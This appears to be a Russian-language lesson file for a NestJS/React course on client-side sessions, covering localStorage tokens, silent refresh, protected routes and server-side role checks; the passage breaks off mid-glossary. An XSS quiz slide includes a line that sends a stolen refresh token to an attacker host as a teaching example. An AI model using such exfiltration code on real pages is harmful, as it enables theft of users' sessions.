/* NestJS #15. Сессия на клиенте
   Переделан 27.11 ночью по образцу TypeScript #1 и порядку слайдов docs/STANDARD.md §2.6.0: цели и главное для итога, две разминки
   голосованием, «без кода» шаблоном движка (абонемент в кошельке), у каждой темы вопрос до объяснения и действие после.
   Свой вид «жизнь сессии» в теме закрытых страниц. Задания прежние. */
(() => {
  const CODE = 'async function request(method, path, body, retry = true) {\n  const access = getAccess();            // из localStorage\n  const headers = access\n    ? { Authorization: "Bearer " + access } : {};\n  const res = await fetch(API + path, { method, headers });\n  if (res.status === 401 && access) {\n    if (retry && (await refreshOnce()))   // новая пара?\n      return request(method, path, body, false);\n    setSession(null);                    // сессии нет\n    dispatchEvent(new Event("auth:expired"));\n  }\n  if (!res.ok) throw new ApiError(res.status, …);\n  return res.json();\n}';
  // url — адресная строка; store — [access, refresh] в localStorage; net — [метод, адрес, статус, класс]
  const P = [
    { line: [], url: '/admin  →  /login', store: ['—', '—'], net: [], res: 'state.from = "/admin" — запомнили', say: 'Открыли закрытую страницу без входа. RequireAuth не рисует её, а перекидывает на /login — и запоминает, куда человек хотел.', term: 'Navigate' },
    { line: [], url: '/login  →  /admin', store: ['eyJhbGci… (15 мин)', 'kQ9x… (7 дней)'], net: [['POST', '/auth/login', '200', 'ok'], ['GET', '/me', '200', 'ok']], res: 'вошли и вернулись на /admin', say: 'Вход вернул пару токенов — кладём в localStorage. navigate(from) — туда, откуда выгнали. RequireAuth спрашивает /me: кто это.', term: 'session' },
    { line: [2, 3, 4], url: '/admin  (F5)', store: ['eyJhbGci… (15 мин)', 'kQ9x… (7 дней)'], net: [['GET', '/me', '200', 'ok']], res: 'после F5 — всё ещё вошли', say: 'F5 стирает состояние React, но не localStorage. useState(getAccess) — и сессия поднимается сама.', term: 'localStorage' },
    { line: [6, 7, 8], url: '/  (через 16 минут)', store: ['eyJ…новый', 'Pp2m…новый'], net: [['GET', '/notes', '401', 'bad'], ['POST', '/auth/refresh', '200', 'work'], ['GET', '/notes', '200', 'ok']], res: 'пользователь ничего не заметил', say: 'access истёк — сервер ответил 401. Клиент сам меняет refresh на новую пару и ПОВТОРЯЕТ запрос. Один раз — retry = false.', term: 'silent refresh' },
    { line: [7], url: '/  (три запроса сразу)', store: ['eyJ…новый', 'Zt8c…новый'], net: [['GET', '/me', '401', 'bad'], ['GET', '/notes', '401', 'bad'], ['POST', '/auth/refresh', '200', 'work'], ['GET', '/me', '200', 'ok'], ['GET', '/notes', '200', 'ok']], res: 'один refresh на всех', say: 'Два 401 одновременно — refresh всё равно один: общий Promise. Иначе второй refresh придёт со старым токеном и получит 401 (ротация).', term: 'race condition' },
    { line: [9, 10], url: '/  →  /login', store: ['—', '—'], net: [['GET', '/me', '401', 'bad'], ['POST', '/auth/refresh', '401', 'bad']], res: 'Сессия истекла — войдите снова', err: true, say: 'refresh тоже не подошёл (прошла неделя или выход на другом устройстве). Чистим токены, событие auth:expired — и на страницу входа с объяснением.', term: 'auth:expired' },
    { line: [], url: '/  →  /login', store: ['—', '—'], net: [['POST', '/auth/logout', '204', 'ok']], res: 'вышли — и на сервере тоже', say: '«Выйти»: сначала сервер удаляет refresh из базы, потом чистим localStorage и кэш React Query. Украденным refresh больше не войти.', term: 'logout' },
  ];

  window.LESSON = {
    track: 'nest', n: 15, title: 'Сессия на клиенте', standard: 2,
    methods: ['localStorage', 'createContext', 'useContext', 'Navigate', 'useLocation', 'useNavigate', 'Outlet', 'NavLink', 'removeQueries', 'staleTime', 'dispatchEvent'],
    materials: {
      joint: { title: 'Практика: вход на странице', files: ['TASK.ts', 'web/src/api.ts', 'web/src/App.tsx', 'web/src/pages/NotesPage.tsx', 'web/src/main.tsx', 'api/src/setup.ts'] },
      solo: { title: 'Дополнительно: регистрация в дневнике', files: ['TASK.ts', 'web/src/auth.tsx', 'web/src/App.tsx', 'web/src/pages/LoginPage.tsx', 'web/src/pages/DiaryPage.tsx'] },
      homework: { title: 'Домашнее задание: защищённые страницы', files: ['TASK.ts', 'web/src/api.ts', 'web/src/auth.tsx', 'web/src/App.tsx', 'web/src/pages/Layout.tsx', 'web/src/types.ts'] },
    },
    platform: {
      homework: `«Защищённые страницы»

React-клиент для API с двумя токенами и ролями: после входа возвращаем на страницу, с которой выгнали; страница админки только для роли admin; пара токенов в localStorage и тихое обновление — при 401 один общий refresh и один повтор запроса; если refresh не подошёл — «Сессия истекла»; выход сначала на сервере (POST /auth/logout), потом на клиенте.

Как делать:
1. Скачайте homework.zip и распакуйте. Откройте папку в VS Code. В ней две папки: api и web.
2. Терминал 1: cd api → npm install → npm run db:reset → npm start.
3. Терминал 2: cd web → npm install → npm run dev → откройте http://localhost:5173.
4. Сравнивайте строки в консоли браузера (F12) с «Проверка:» в TASK.ts.
5. Проверка типов: в web — npm run check, 0 ошибок.

Что нужно сделать (4 шага):
• возврат на нужную страницу после входа;
• страница только для роли;
• два токена и тихое обновление;
• выход на сервере и конец сессии.

В конце TASK.ts письменно ответьте на 3 вопроса.
Если что-то забыли — презентация урока или шпаргалка SUMMARY.md в архиве.`,
    },

    cover: {
      goals: [
        // третье значение — главное по теме одной строкой: его учитель открывает в итоге урока (docs/STANDARD.md §2.6.3)
        ['Хранить токены в браузере', 'store', '`localStorage` переживает F5; access короткий, refresh с ротацией'],
        ['Держать сессию в контексте', 'context', '`AuthProvider` с `useState(getToken)`; выход чистит кэш запросов'],
        ['Закрыть страницы без входа', 'guard', '`RequireAuth` и `<Navigate to="/login" state={{ from }}>`'],
        ['Обновлять токен незаметно', 'refresh', 'На 401 один общий `refreshOnce` и один повтор, не вышло: на вход'],
        ['Отличать удобство на клиенте от защиты', 'security', 'Скрытая кнопка это удобство; защищают `@Roles` и проверки сервера'],
      ],
    },
    end: {
      next: 'NestJS #16: финальный хакатон, безопасный FullStack своими руками.',
    },

    // «Без кода» (шаблон движка scene): абонемент в кошельке, турникет без него не пустит, продление само; это токены, RequireAuth и refresh
    scene: { main: { steps: [{ art: 'stamps', label: 'В кошельке', n: 3, title: 'АБОНЕМЕНТ', say: 'Абонемент в спортзал лежит в кошельке, а не в голове: вышли из зала и вернулись, он всё ещё с вами.' }, { art: 'lights', label: 'Турникет', on: 'red', say: 'Без абонемента у турникета красный свет, и вас отправляют на кассу.' }, { art: 'board', label: 'Продлили сами', screen: true, title: 'АБОНЕМЕНТ', rows: [['был до', '10:15'], ['теперь до', '10:30'], ['продлён', 'сам ✓']], say: 'Срок кончился, но администратор продлевает абонемент сам по карте клиента. Вы и не заметили.' }, { art: 'editor', label: 'React', ok: true, lines: ['useState(getToken)', 'refreshOnce()'], bad: [2, 0, 13], tip: 'тихо продлить', say: 'В браузере абонемент это токены в localStorage, турникет это RequireAuth, а продление это тихий refresh.' }], sum: 'Токен в браузере, без него страницы закрыты, истёк: тихо продлеваем.', term: 'session — сессия' } },

    views: {
      // Жизнь сессии: адрес, localStorage и вкладка Network по шагам
      session(s, st, h) {
        const i = Math.max(0, Math.min(st.step || 0, P.length - 1)), t = P[i];
        const store = ['access', 'refresh'].map((k, n) => '<div class="ss-key' + (t.store[n] === '—' ? ' empty' : '') + '"><span>' + k + '</span><b>' + h.esc(t.store[n]) + '</b></div>').join('');
        const net = t.net.length ? t.net.map(([m, u, c, cls]) => '<tr class="' + cls + '"><td>' + m + '</td><td>' + h.esc(u) + '</td><td>' + c + '</td></tr>').join('') : '<tr><td colspan="3">запросов нет</td></tr>';
        return '<div class="pair ns-pair"><div class="pane left"><div class="pane-heading"><span>web/src/api.ts</span><span>ШАГ ' + (i + 1) + ' / ' + P.length + '</span></div>' + h.codeWindow(CODE, { active: t.line, caption: 'api.ts' }) + h.stepButtons(i, P.length) + '</div>'
          + '<div class="pane right"><div class="mem-step">' + h.rich(t.say) + h.term(t.term) + '</div>'
          + '<div class="jt-req"><span class="caps">адрес</span><b>localhost:5173' + h.esc(t.url) + '</b></div>'
          + '<div class="ss-store"><span class="caps">localStorage</span>' + store + '</div>'
          + '<div class="db-table fs-net"><span class="caps">F12 → Network</span><table><thead><tr><th>метод</th><th>адрес</th><th>статус</th></tr></thead><tbody>' + net + '</tbody></table></div>'
          + '<div class="ns-res' + (t.err ? ' err' : '') + '"><span class="caps">итог</span><b>' + h.esc(t.res) + '</b></div></div></div>';
      },
    },

    slides: [
      { self: 'Тема урока: сессия в браузере. Где хранить токены, как держать вход в контексте, закрыть страницы без входа, незаметно обновлять токен и чем удобство на клиенте отличается от защиты.\n\nНа обложке пять умений: в конце урока проверьте по ним себя.',
        type: 'cover', section: 'Начало', minutes: 1, notes: 'Прочитайте вслух пять пунктов. Токены уроков 12 и 13 приходят на фронтенд урока 14.' },
      { self: 'Разминка по уроку NestJS #14: fetch не бросает ошибку на коды 400 и 401, статус проверяем сами через res.ok.\n\nСегодня по 401 будем тихо обновлять токен.',
        type: 'quiz', vote: true, tag: 'разминка', section: 'Разминка', title: 'Вспомним <em>fetch</em>', lead: 'Урок NestJS #14: res.ok.', minutes: 2,
        code: 'const res = await fetch(API + "/notes", { headers });\n// токен истёк: сервер ответил 401', question: 'Что сделает fetch?',
        choices: ['Вернёт res со status 401', 'Бросит ошибку', 'Сам обновит токен', 'Перезагрузит страницу'], correct: 0,
        explain: 'fetch бросает только при сетевой ошибке. На 401 он вернёт ответ, и статус проверяем сами.', notes: 'Голосование.' },
      { self: 'Разминка по уроку NestJS #12: refresh обменивают на новую пару, а старый удаляют. Повторно он не сработает.\n\nСегодня этот обмен будет делать страница сама.',
        type: 'quiz', vote: true, tag: 'разминка', section: 'Разминка', title: 'Вспомним <em>refresh</em>', lead: 'Урок NestJS #12: два токена.', minutes: 2,
        code: '// POST /auth/refresh\n{ "refreshToken": "kQ9…" }', question: 'Что вернёт сервер?',
        choices: ['Новую пару, старый refresh удалён', 'Тот же access', 'Только refresh', 'Пароль'], correct: 0,
        explain: 'Сервер находит refresh в базе, удаляет его и выдаёт новую пару. Это ротация.', notes: 'Голосование.' },
      { self: 'Сессия похожа на абонемент в спортзал. Он лежит в кошельке и переживает выход из зала. Без него турникет не пустит. Кончился срок: администратор продлевает сам, и вы не замечаете.\n\nЛистайте шаги кнопкой «Следующий шаг».',
        type: 'scene', demo: 'main', id: 'life', tag: 'без кода', section: 'Идея', title: 'Сессия: <em>абонемент в кошельке</em>',
        lead: 'Хранится, проверяется, продлевается.', minutes: 2, notes: 'Без кода. Спросите: «если абонемент только в голове, пустит ли турникет завтра?»' },
      { self: 'Проверьте себя до объяснения: вошли, получили accessToken, сохранили в useState и нажали F5. Что будет?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Токен', title: 'Где <em>токен</em>?', lead: 'Вошли и нажали F5.', minutes: 2,
        code: 'const [token, setToken] = useState<string | null>(null);\n\nonSuccess: (data) => setToken(data.accessToken)\n\n// F5 …',
        question: 'Что будет после F5?',
        choices: ['Токен пропал: снова вход', 'Токен остался в useState', 'Браузер сам отправит токен', 'Сервер вспомнит пользователя'], correct: 0,
        explain: 'Состояние React живёт до перезагрузки. Чтобы пережить F5, токен кладут в localStorage и читают оттуда при старте.',
        notes: 'Голосование до объяснения. Покажите вживую.' },
      { self: 'localStorage переживает F5, и это самый простой вариант. Но его видит любой JS на странице: если попал чужой скрипт (XSS), он прочитает токены.\n\nhttpOnly cookie скрипт не прочитает, но нужна настройка сервера. Сегодня localStorage и короткий access: учебный и частый вариант.',
        id: 'store', focus: [[1, 2], [4, 4], [6, 7]], type: 'theory', tag: 'тема 1 из 5', section: 'Токен', title: 'Где <em>хранить</em> токен',
        lead: 'У каждого места своя цена.', minutes: 2, file: 'web/src/session.ts',
        code: '// 1. localStorage: переживает F5, виден JS страницы\nlocalStorage.setItem("access", pair.accessToken);\n\n// 2. память (useState): пропадёт после F5\n\n// 3. cookie httpOnly: JS не видит вовсе,\n//    браузер шлёт сам (нужна настройка сервера)\n\n// в любом случае: access короткий, refresh с ротацией',
        items: [['localStorage', 'Переживает F5, но виден скриптам.', 'localStorage — хранилище'], ['httpOnly cookie', 'Скрипт не прочитает.', 'cookie — куки'], ['Сегодня', 'localStorage и короткий access.', 'trade-off — выбор']],
        notes: 'XSS: на страницу попал чужой JS. React экранирует текст: не используйте dangerouslySetInnerHTML с чужими данными.' },
      { self: 'Проверьте себя: на страницу попал чужой скрипт. Чем опасен localStorage?', type: 'quiz', vote: true, tag: 'проверка', section: 'Токен',
        title: 'Чужой <em>скрипт</em>', lead: 'XSS на странице.', minutes: 2,
        code: '// на страницу попал чужой скрипт (XSS)\nconst stolen = localStorage.getItem("refresh");\nfetch("https://evil.example/steal?t=" + stolen);',
        question: 'Чем опасен localStorage?', choices: ['Чужой скрипт прочитает токены', 'Он стирается после F5', 'Сервер его видит', 'Ничем'], correct: 0,
        explain: 'Всё, что видит JS страницы, увидит и чужой скрипт. Поэтому access короткий, а refresh с ротацией.', notes: 'Голосование.' },
      { self: 'Проверьте себя до объяснения: Айпери вышла, на том же компьютере вошёл Бекзат и видит заметки Айпери. Почему?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Контекст', title: 'Чужие <em>заметки</em>', lead: 'Один компьютер, двое.', minutes: 2,
        code: 'function logout() {\n  setToken(null);\n  navigate("/login");\n}\n// React Query: ["notes"] лежит в кэше',
        question: 'Почему Бекзат видит заметки Айпери?', choices: ['Кэш запросов не очищен', 'Токен не удалён', 'Сервер отдал чужие', 'Браузер запомнил'],
        correct: 0, explain: 'Сервер отдал бы Бекзату только его заметки, но страница показывает старые из кэша. При выходе кэш чистят.',
        notes: 'Голосование до объяснения.' },
      { self: 'Вошли мы или нет, хранится в одном месте: AuthProvider в контексте React. Любая страница спрашивает useAuth().\n\nuseState(getToken) с функцией читает localStorage один раз при старте: после F5 вход на месте.\n\nВыход чистит токены и кэш запросов: данные прошлого пользователя не покажутся.',
        id: 'context', focus: [[2, 2], [4, 7], [8, 10]], type: 'theory', tag: 'тема 2 из 5', section: 'Контекст', title: 'Сессия <em>в контексте</em>',
        lead: 'Один источник правды: вошли или нет.', minutes: 2, file: 'web/src/auth.tsx',
        code: 'export function AuthProvider({ children }) {\n  const [token, setTokenState] = useState(getToken); // F5!\n  const login = (t) => { setToken(t); setTokenState(t); };\n  const logout = () => {\n    setToken(null); setTokenState(null);\n    queryClient.removeQueries();   // данные прошлого\n  };\n  const value = { token, login, logout };\n  return <AuthContext.Provider value={value}>\n    {children}</AuthContext.Provider>;\n}',
        items: [['useState(getToken)', 'Прочитать localStorage один раз.', 'lazy init — ленивое начало'], ['removeQueries', 'Чужие данные не покажутся.', 'cache — кэш'], ['Контекст', 'Любая страница знает, вошли ли.', 'context — контекст']],
        notes: 'Контекст из React #9: тот же Provider, только про вход.' },
      { self: 'Попробуйте сами: вход переживает F5, выход чистит кэш.', type: 'try', tag: 'пропуски', section: 'Контекст', title: 'Вход и <em>выход</em>',
        lead: 'Скажите, что вписать вместо ___. Потом откроем решение.', minutes: 2,
        code: [['задача', '// после F5 вход на месте\n// при выходе чужие данные\n// не показываются']], file: 'web/src/auth.tsx',
        task: 'Что вписать вместо каждого ___?',
        how: 'const [token, setTokenState] = useState(___);\nconst logout = () => {\n  setToken(null); setTokenState(null);\n  queryClient.___();\n};',
        answer: 'const [token, setTokenState] = useState(getToken);\nconst logout = () => {\n  setToken(null); setTokenState(null);\n  queryClient.removeQueries();\n};',
        lines: [['getToken', 'функция: прочитать localStorage при старте.'], ['removeQueries', 'очистить кэш запросов.']],
        notes: 'Доп. вопрос: «а useState(getToken())?» Тоже работает, но читает localStorage при каждой отрисовке.' },
      { self: 'Проверьте себя до объяснения: пользователь не вошёл и открыл /admin. Что должно случиться?', type: 'quiz', vote: true, tag: 'как думаете',
        section: 'Страницы', title: 'Закрытая <em>страница</em>', lead: '/admin без входа.', minutes: 2,
        code: '// пользователь не вошёл\n// открыл http://localhost:5173/admin', question: 'Что должно случиться?',
        choices: ['На /login, после входа обратно', 'Пустая страница', 'Ошибка 401 на экране', 'На главную'], correct: 0,
        explain: 'Страницу без входа не рисуем: отправляем на /login и запоминаем адрес. После входа возвращаем туда, куда хотели.',
        notes: 'Голосование до объяснения.' },
      { self: 'RequireAuth это охранник страниц, как JwtGuard, только в браузере. Нет токена: Navigate отправляет на /login и запоминает адрес в state.from.\n\nТокен есть, но жив ли он? Спрашиваем сервер /auth/me и пока показываем «Проверяем вход…».\n\nreplace нужен, чтобы «Назад» не возвращал на закрытую страницу.',
        id: 'guard', focus: [[5, 6], [6, 6], [4, 7]], type: 'theory', tag: 'тема 3 из 5', section: 'Страницы', title: 'Закрытые <em>страницы</em>',
        lead: 'RequireAuth: охранник, как JwtGuard, только в браузере.', minutes: 2, file: 'web/src/RequireAuth.tsx',
        code: 'function RequireAuth({ children }) {\n  const { token } = useAuth();\n  const location = useLocation();\n  const me = useMe();          // кто это? /auth/me\n  if (!token) return <Navigate to="/login" replace\n    state={{ from: location.pathname }} />;\n  if (me.isPending) return <p>Проверяем вход…</p>;\n  return children;\n}\n<Route path="/" element={\n  <RequireAuth><NotesPage /></RequireAuth>} />',
        items: [['Navigate', 'Перекинуть, не рисуя страницу.', 'redirect — перенаправление'], ['state.from', 'После входа туда, куда хотели.', 'return URL — адрес возврата'], ['/auth/me', 'Токен есть, но жив ли?', 'session check — проверка']],
        notes: 'Покажите DevTools: Application → Local Storage, удалите access и обновите страницу.' },
      { self: 'Пройдите по шагам жизнь сессии: закрытая страница без входа, вход и возврат, F5, истёкший access и тихое обновление, три запроса сразу, истёкший refresh и выход.', type: 'session', tag: 'жизнь сессии', section: 'Страницы', title: 'Жизнь <em>сессии</em>', lead: 'Нажимайте «Следующий шаг»: адрес, localStorage и Network.', minutes: 2, steps: P.length, notes: 'Откройте DevTools → Application → Local Storage на живой практике.' },
      { self: 'Проверьте себя: вошли на /login, а пришли туда с /admin. Куда вести после входа?', type: 'quiz', vote: true, tag: 'проверка', section: 'Страницы',
        title: 'Куда <em>вернуть</em>?', lead: 'Пришли с /admin.', minutes: 2,
        code: '// LoginPage после успешного входа\nconst from = location.state?.from ?? "/";\nnavigate(from, { replace: true });\n// на /login пришли с /admin',
        question: 'Куда поведёт navigate?', choices: ['На /admin', 'На /', 'На /login', 'Никуда'], correct: 0,
        explain: 'RequireAuth запомнил адрес в state.from. После входа ведём туда, куда хотели.', notes: 'Голосование.' },
      { self: 'Проверьте себя до объяснения: три запроса сразу получили 401, токен истёк. Сколько раз обновлять токен?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Обновление', title: 'Три <em>401</em>', lead: 'Токен истёк у трёх запросов.', minutes: 2,
        code: 'GET /me      401\nGET /notes   401\nGET /tags    401', question: 'Сколько раз обновлять?',
        choices: ['Один раз: общий Promise', 'Три раза', 'Ни разу: сразу на вход', 'По одному через секунду'], correct: 0,
        explain: 'Три refresh подряд сломают ротацию: второй и третий придут со старым refresh и получат 401. Делаем один общий refresh, остальные ждут его.',
        notes: 'Голосование до объяснения.' },
      { self: 'access истёк, а пользователь не должен заметить. request получил 401: один раз вызывает refreshOnce и повторяет запрос с retry = false, чтобы не крутиться по кругу.\n\nrefreshOnce держит один общий Promise: три 401 дают один refresh.\n\nНе вышло: чистим токены и показываем «Сессия истекла».',
        id: 'refresh', focus: [[1, 1], [3, 4], [8, 8]], type: 'theory', tag: 'тема 4 из 5', section: 'Обновление', title: 'Тихое <em>обновление</em>',
        lead: 'access истёк, а пользователь не заметил.', minutes: 3, file: 'web/src/api.ts',
        code: 'let refreshing: Promise<boolean> | null = null;\n\nfunction refreshOnce() {\n  refreshing ??= (async () => {\n    const res = await fetch(API + "/auth/refresh", {\n      method: "POST",\n      body: JSON.stringify({ refreshToken }), … });\n    if (!res.ok) return false;\n    setSession(await res.json());     // новая пара\n    return true;\n  })().finally(() => { refreshing = null; });\n  return refreshing;\n}',
        items: [['Один повтор', 'retry = false: без круга.', 'retry — повтор'], ['Общий Promise', 'Три 401, один refresh.', 'deduplication — без дублей'], ['Не вышло', '«Сессия истекла», вход заново.', 'fallback — запасной путь']],
        notes: 'Так работают перехватчики axios в настоящих проектах. Мы пишем руками, чтобы понять.' },
      { self: 'Попробуйте сами: на 401 один раз обновить токен и повторить запрос.', type: 'try', tag: 'пропуски', section: 'Обновление',
        title: 'Повторите <em>запрос</em>', lead: 'Скажите, что вписать вместо ___. Потом откроем решение.', minutes: 2,
        code: [['задача', '// 401: обновить токен\n// и повторить запрос один раз\n// не вышло: выход']], file: 'web/src/api.ts',
        task: 'Что вписать вместо каждого ___?',
        how: 'if (res.status === 401 && retry) {\n  if (await ___())\n    return request(method, path, body, ___);\n  logout();\n}',
        answer: 'if (res.status === 401 && retry) {\n  if (await refreshOnce())\n    return request(method, path, body, false);\n  logout();\n}',
        lines: [['refreshOnce()', 'один общий refresh.'], ['false', 'повтор без нового refresh: без круга.']],
        notes: 'Доп. вопрос: «а 401 на самом /auth/login?» Это неверный пароль, обновлять нечего.' },
      { self: 'Проверьте себя до объяснения: кнопку «Админка» скрыли для обычных пользователей. Админка защищена?', type: 'quiz', vote: true, tag: 'как думаете',
        section: 'Клиент и сервер', title: 'Скрыли <em>кнопку</em>', lead: 'RequireRole на странице.', minutes: 2,
        code: 'function RequireRole({ role, children }) {\n  const me = useMe();\n  if (me.data?.role !== role) return <p>Нет доступа</p>;\n  return children;\n}',
        question: 'Админка защищена?', choices: ['Нет: запрос пошлют из консоли', 'Да, полностью', 'Да, если ещё скрыть ссылку', 'Только от user'], correct: 0,
        explain: 'Скрытая кнопка не мешает отправить запрос из консоли или curl. Защищает только сервер: @Roles и проверка владельца.',
        notes: 'Голосование до объяснения.' },
      { self: 'Проверка на клиенте это удобство: не показываем лишнего. Защита только на сервере: @Roles и проверка владельца из урока 13.\n\nЛюбой может открыть консоль и отправить запрос сам: если сервер ответит 403, данные целы.\n\nПравило: всё, что на клиенте, можно обойти.',
        id: 'security', focus: [[1, 5], [8, 9], [9, 9]], type: 'theory', tag: 'тема 5 из 5', section: 'Клиент и сервер',
        title: 'Роль на клиенте: <em>не защита</em>', lead: 'Скрыли кнопку, а данные всё ещё на сервере.', minutes: 2, file: 'web/src/RequireRole.tsx',
        code: 'function RequireRole({ role, children }) {\n  const me = useMe();\n  if (me.data?.role !== role)\n    return <p className="forbidden">Нет доступа</p>;\n  return children;\n}\n\n// но любой может открыть консоль:\nfetch("/api/admin/users", { headers: { Authorization } })\n// → 403, потому что @Roles("admin") на сервере',
        items: [['Клиент', 'Удобство: не показываем лишнего.', 'UX — удобство'], ['Сервер', 'Защита: @Roles и владелец.', 'security — защита'], ['Правило', 'Всё на клиенте можно обойти.', 'never trust the client — не доверять клиенту']],
        notes: 'Свяжите с уроком 13: RolesGuard это настоящая защита.' },
      { self: 'Проверьте себя: кнопка «Выйти» удаляет токены и ведёт на вход. Что забыли?', type: 'quiz', vote: true, tag: 'проверка',
        section: 'Клиент и сервер', title: 'Кнопка <em>«Выйти»</em>', lead: 'Выход только в браузере.', minutes: 2,
        code: 'function logout() {\n  localStorage.removeItem("access");\n  localStorage.removeItem("refresh");\n  navigate("/login");\n}',
        question: 'Что забыли?', choices: ['Сказать серверу и почистить кэш', 'Ничего: токенов нет', 'Перезагрузить страницу', 'Удалить cookie'], correct: 0,
        explain: 'Если refresh украли раньше, им всё ещё можно войти: сервер о выходе не знает. Нужен POST /auth/logout, а кэш покажет данные прошлого пользователя.',
        notes: 'Голосование.' },
      { self: 'Типичные ошибки. Прочитайте, что хотели и что получилось, и ответьте на вопрос до того, как откроете исправление.', type: 'bugs', tag: 'отладка',
        section: 'Ошибки', title: 'Почему <em>не так</em>?', lead: 'Ошибки сессии в браузере.', minutes: 3, notes: 'Каждую легко повторить вживую.' },
      { type: 'type', tag: 'на время', section: 'Практика', title: 'Печатаем <em>код</em>', lead: 'Код из тем урока: наберите его сами и сравните с прошлым разом.', minutes: 5, self: "Нажмите на код и печатайте прямо по нему, пока идёт время. Ещё не набранное — бледное, набранное верно — ярким цветом, ошибка — красным. Раскладка — английская. Отступы в начале строк можно не ставить. Результат — знаков в минуту: в следующий раз сравните с собой.", notes: 'Выберите время на код (− и +) и нажмите «Старт» — у всех пойдёт время; самим печатать не нужно. Под кодом видно, кто сколько набрал. «Закончить» — остановить раньше, «Следующий код» — дальше. Цель — привычка печатать код быстро, а не соревнование: результат каждый видит только свой.' },
      { self: 'В классе эту практику каждый делает сам, шаг за шагом, а преподаватель помогает. Сделайте так же.\n\nСкачайте ZIP и распакуйте. Два терминала: в папке api npm install и npm start, в папке web npm install и npm run dev. Смотрите DevTools: Application → Local Storage и Network.',
        type: 'practice', practice: 'joint', tag: 'каждый сам', section: 'Практика', title: 'Практика: <em>вход на странице</em>',
        lead: 'Токен в каждом запросе, AuthProvider, страница входа, RequireAuth, шапка и выход, плохой токен.', minutes: 30,
        notes: 'Каждый делает сам по шагам ТЗ, вы ходите по классу и помогаете; где многие застряли, покажите шаг на экране. Сценарий: teacher/JOINT-GUIDE.md.' },
      { self: 'Проверьте себя: это те же пункты, что были на обложке. Получится сделать каждый без подсказки? Если не уверены, нажмите «К слайду» и вернитесь к теме.\n\nПотом пройдите тест урока. Дальше самостоятельная работа и домашнее задание.',
        type: 'end', section: 'Итог', minutes: 3, notes: 'Откройте пункты по одному: группа говорит своими словами, вы открываете главное. Потом тест урока.' },
      { self: 'Весь урок на одном экране. Если какая-то строка непонятна, вернитесь к слайду с этой темой (кнопка «Слайды» внизу справа или клавиша G).',
        type: 'summary', part: 'concepts', tag: 'шпаргалка', section: 'Итог', title: 'Весь урок <em>на одном экране</em>',
        lead: 'Сфотографируйте или скачайте: она есть в архиве.', minutes: 1, notes: 'Не читайте: покажите и скажите, что она есть в архиве (SUMMARY.md).' },
      { self: 'Дополнительное задание: регистрация в дневнике. Адреса /login и /register, регистрация и сразу вход, шапка с выходом.\n\nПосле каждого шага смотрите Local Storage и Network.',
        type: 'practice', practice: 'solo', tag: 'по желанию', section: 'Практика', title: 'Дополнительно: <em>регистрация в дневнике</em>',
        lead: 'Адреса /login и /register, регистрация и сразу вход, шапка с выходом.', minutes: 10,
        notes: 'Для тех, кто сделал практику урока раньше. Подглядывать в практику урока можно. Не успели: по желанию дома.' },
    ],

    bugs: [
      { title: 'Токен в useState', problem: 'Вошли в приложение, нажали F5 — снова просит войти.', ask: 'Где хранится токен?', bad: 'const [token, setToken] = useState(null);\n// F5 → снова вход', good: 'const [token, setToken] = useState(getToken);\n// getToken читает localStorage', why: 'Состояние React живёт до перезагрузки. localStorage — дольше.' },
      { title: 'Забыли Bearer', problem: 'Токен отправляем, а сервер отвечает 401 «Нужен токен».', ask: 'В каком виде ждут заголовок Authorization?', bad: 'headers: { Authorization: token }', good: 'headers: { Authorization: "Bearer " + token }', why: 'JwtGuard ждёт «Bearer <токен>» — иначе 401 «Нужен токен».' },
      { title: 'Вечный повтор', problem: 'Токен истёк — и запросы обновления пошли без конца.', ask: 'Сколько раз можно повторять запрос?', bad: 'if (res.status === 401) {\n  await refresh();\n  return request(method, path); // и снова 401…\n}', good: 'if (retry && (await refreshOnce()))\n  return request(method, path, body, false);', why: 'Повтор — ровно один. Иначе бесконечный круг запросов.' },
      { title: 'Кэш прошлого', problem: 'Вышли из аккаунта, вошёл другой пользователь — и видит чужие заметки.', ask: 'Что нужно очистить при выходе?', bad: 'logout() { setToken(null); }\n// Бекзат видит заметки Айпери', good: 'logout() { setToken(null);\n  queryClient.removeQueries(); }', why: 'React Query помнит ответы. При смене пользователя — чистим.' },
      { title: 'Вход по кругу', problem: 'Ввели неверный пароль — и получили «Сессия истекла», вход по кругу.', ask: 'Как отличить неверный пароль от истёкшей сессии?', bad: '// 401 на /auth/login → «Сессия истекла»\nif (res.status === 401) logout();', good: 'if (res.status === 401 && token) …\n// без токена 401 — это неверный пароль', why: 'Неверный пароль — не истёкшая сессия. Смотрим, был ли токен.' },
      { title: 'Защита только на клиенте', problem: 'Кнопка «Удалить» видна только админу, а удалить может любой через консоль.', ask: 'Где на самом деле защищают права?', bad: '// кнопка «Удалить» видна только admin\n// а на сервере @Roles нет', good: '@Roles("admin") @Delete(":id") …\n// + RequireRole для удобства', why: 'Клиент можно обойти консолью. Защищает только сервер.' },
    ],

    practice: {
      joint: {
        title: 'Вход на странице', files: 'TASK.ts',
        tasks: [
          ['Токен', 'localStorage', 'Bearer'],
          ['Контекст', 'AuthProvider', 'НОВОЕ'],
          ['Вход', 'LoginPage', '401 / 200'],
          ['Охрана', 'RequireAuth', 'Navigate'],
          ['Кто я', 'useMe', 'staleTime'],
          ['F5', 'useState(getToken)', 'остались'],
          ['Плохой токен', 'auth:expired', 'Вход'],
          ['Итог', 'консоль', '9 строк'],
        ],
      },
      solo: {
        title: 'Регистрация в дневнике', files: 'TASK.ts',
        tasks: [
          ['Адреса', 'Routes', '/register'],
          ['Ссылки', 'Link', 'вход ↔ рег.'],
          ['Регистрация', 'register + login', '201 → 200'],
          ['Ошибки', 'с сервера', '400, 409'],
          ['Шапка', 'useMe', 'Выйти'],
          ['Итог', 'консоль', '6 строк'],
        ],
      },
    },

    glossary: [
      ['Сессия', 'session', '«сешн»', 'вошёл и остался'],
      ['Хранилище браузера', 'localStorage', '«локал сторидж»', 'переживает F5'],
      ['Контекст', 'context', '«контекст»', 'AuthProvider'],
      ['Защищённый маршрут', 'protected route', '«протектед раут»', 'RequireAuth'],
      ['Перенаправление', 'redirect', '«редирект»', '<Navigate to="/login" />'],
      ['Адрес возврата', 'return URL', '«ретёрн ю-ар-эл»', 'state.from'],
      ['Тихое обновление', 'silent refresh', '«сайлент рефреш»', '401 → refresh → повтор'],
      ['Повтор запроса', 'retry', '«ретрай»', 'ровно один'],
      ['Гонка', 'race condition', '«рейс кондишн»', 'два refresh сразу'],
